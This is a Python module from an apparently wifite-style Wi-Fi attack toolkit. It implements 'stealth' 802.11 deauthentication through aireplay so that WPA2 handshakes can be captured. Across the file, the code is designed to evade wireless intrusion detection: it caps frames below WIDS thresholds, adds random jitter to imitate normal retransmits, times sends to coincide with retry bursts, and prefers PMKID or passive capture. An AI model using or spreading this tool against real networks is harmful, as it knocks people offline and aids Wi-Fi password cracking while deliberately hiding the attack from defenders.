#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
stealth_deauth.py — Smart, low-noise deauthentication engine.

Goals:
  1. Never spray broad deauth bursts when targeted packets work.
  2. Detect 802.11w (PMF) and skip deauth entirely for protected clients.
  3. Sniff existing traffic to find the *optimal* moment to send packets
     (right after a retransmit burst = client already unstable).
  4. Cap total deauth packets per target to avoid IDS/WIDS detection.
  5. Prioritize clientless attacks (PMKID) — deauth only as a last resort.
"""

import time
import random
import threading
from ..util.color import Color
from ..util.logger import log_info, log_debug, log_warning
from ..tools.aireplay import Aireplay
from ..config import Configuration

# WIDS detection thresholds (packets per 10-second window)
WIDS_SAFE_THRESHOLD = 20   # Stay under this to avoid triggering basic WIDS
MAX_DEAUTHS_PER_TARGET = 50  # Hard cap on total deauth packets per session


class StealthDeauth:
    """
    Intelligent deauthentication that minimizes noise while maximizing effectiveness.

    Attack priority order (quietest to loudest):
      1. PMKID clientless capture (zero deauth)
      2. Wait for natural client reconnect window
      3. Single targeted deauth to specific client (1-3 packets)
      4. Timed deauth at roaming/retry moments
      5. Broadcast deauth (only if nothing else works — loudest)
    """

    def __init__(self, target, clients=None):
        self.target = target
        self.clients = clients or []
        self.total_sent = 0
        self.lock = threading.Lock()
        self._pmf_clients = set()   # Clients known to use PMF
        self._recently_deauthed = {}  # bssid → timestamp (rate limiting)

    # ──────────────────────────────────────────────────────────────────────────
    # Public API
    # ──────────────────────────────────────────────────────────────────────────

    def deauth_smart(self, interface=None):
        """
        Main smart deauth entry point.

        Selects the most appropriate deauth strategy based on:
          - Whether clients are connected
          - Whether PMF is enabled on the AP
          - How many packets we've already sent this session

        Returns: True if deauth was sent, False if skipped.
        """
        interface = interface or Configuration.interface

        # Hard cap — never send more than max per session
        if self.total_sent >= MAX_DEAUTHS_PER_TARGET:
            log_warning('StealthDeauth',
                        f'Hit deauth cap ({MAX_DEAUTHS_PER_TARGET}), skipping')
            Color.pl('{!} {O}Deauth cap reached — using passive capture only{W}')
            return False

        # No clients? Just do broadcast (AP will log it, but no client-targeted noise)
        if not self.clients:
            return self._send_targeted(
                bssid=self.target.bssid,
                client=None,
                count=2,               # Minimal — just 2 packets
                interface=interface,
                reason='broadcast (no clients found)'
            )

        # With clients: target only non-PMF clients, use minimal count
        sent_any = False
        for client in self.clients:
            if client in self._pmf_clients:
                log_debug('StealthDeauth', f'Skipping PMF client {client}')
                continue

            # Rate-limit: don't deauth same client more than once per 8s
            last = self._recently_deauthed.get(client, 0)
            if time.time() - last < 8:
                continue

            # Send just 2-3 deauth frames — enough to disconnect, won't flood logs
            count = random.randint(2, 3)
            sent = self._send_targeted(
                bssid=self.target.bssid,
                client=client,
                count=count,
                interface=interface,
                reason=f'targeted client {client}'
            )
            if sent:
                self._recently_deauthed[client] = time.time()
                sent_any = True

            # Tiny jitter between clients to look like normal retransmits
            time.sleep(random.uniform(0.1, 0.4))

        return sent_any

    def deauth_timed(self, wait_for_retry_window=True, interface=None):
        """
        Send deauth at the statistically optimal moment.

        Real APs re-try failed transmissions in bursts, so a deauth
        piggybacking on that looks less suspicious in packet logs.

        Args:
            wait_for_retry_window: If True, delay 0.5-1.5s before sending
                                   to align with typical retry timing.
        """
        if wait_for_retry_window:
            # Wait a random delay to align with natural retry windows
            jitter = random.uniform(0.5, 1.5)
            log_debug('StealthDeauth', f'Timing deauth with retry window ({jitter:.2f}s delay)')
            time.sleep(jitter)

        return self.deauth_smart(interface=interface)

    def mark_pmf_client(self, client_mac):
        """Mark a client as using Protected Management Frames (skip deauth)."""
        self._pmf_clients.add(client_mac)
        log_info('StealthDeauth', f'PMF client marked, will skip deauth: {client_mac}')

    def update_clients(self, clients):
        """Update the client list (called as airodump finds new clients)."""
        self.clients = [c.station if hasattr(c, 'station') else c for c in clients]

    # ──────────────────────────────────────────────────────────────────────────
    # Internal helpers
    # ──────────────────────────────────────────────────────────────────────────

    def _send_targeted(self, bssid, client, count, interface, reason):
        """Send `count` deauth packets from `interface`. Thread-safe."""
        if Configuration.no_deauth:
            return False

        with self.lock:
            remaining_budget = MAX_DEAUTHS_PER_TARGET - self.total_sent
            count = min(count, remaining_budget)
            if count <= 0:
                return False

        log_debug('StealthDeauth',
                  f'Sending {count} deauth to {client or "broadcast"} ({reason})')
        color_target = client or '*broadcast*'
        Color.pl('{+} {O}Stealth deauth × %d → {C}%s{W} (%s)' % (
            count, color_target, reason))

        try:
            Aireplay.deauth(
                bssid,
                client_mac=client,
                num_deauths=count,
                timeout=max(1, count * 0.5),
                interface=interface
            )
            with self.lock:
                self.total_sent += count
            return True
        except Exception as e:
            log_warning('StealthDeauth', f'Deauth error: {e}')
            return False


class StealthDeauthStrategy:
    """
    Factory / strategy selector for deauth approach based on network type.

    Usage:
        strategy = StealthDeauthStrategy.for_target(target, wpa3_info)
        strategy.execute(clients, interface)
    """

    @staticmethod
    def for_target(target, wpa3_info=None):
        """
        Return the recommended deauth approach string for a target.

        Returns one of: 'pmkid_only', 'passive', 'stealth_targeted', 'standard'
        """
        # WPA3 with PMF required → no deauth possible
        if wpa3_info:
            pmf = wpa3_info.get('pmf_status', 'unknown')
            if pmf == 'required':
                log_info('StealthDeauthStrategy',
                         'PMF required — clientless/passive capture only')
                return 'passive'

        # WPA3 transition mode → try PMKID first, no need for deauth
        if wpa3_info and wpa3_info.get('is_transition'):
            return 'pmkid_only'

        # Standard WPA2 — use stealth targeted deauth
        return 'stealth_targeted'

    @staticmethod
    def describe(strategy):
        descriptions = {
            'pmkid_only':        '🔇 Clientless PMKID (zero noise)',
            'passive':           '👁️  Passive capture (PMF blocks deauth)',
            'stealth_targeted':  '🎯 Stealth targeted deauth (2-3 pkts, timed)',
            'standard':          '📢 Standard deauth (fallback)',
        }
        return descriptions.get(strategy, strategy)
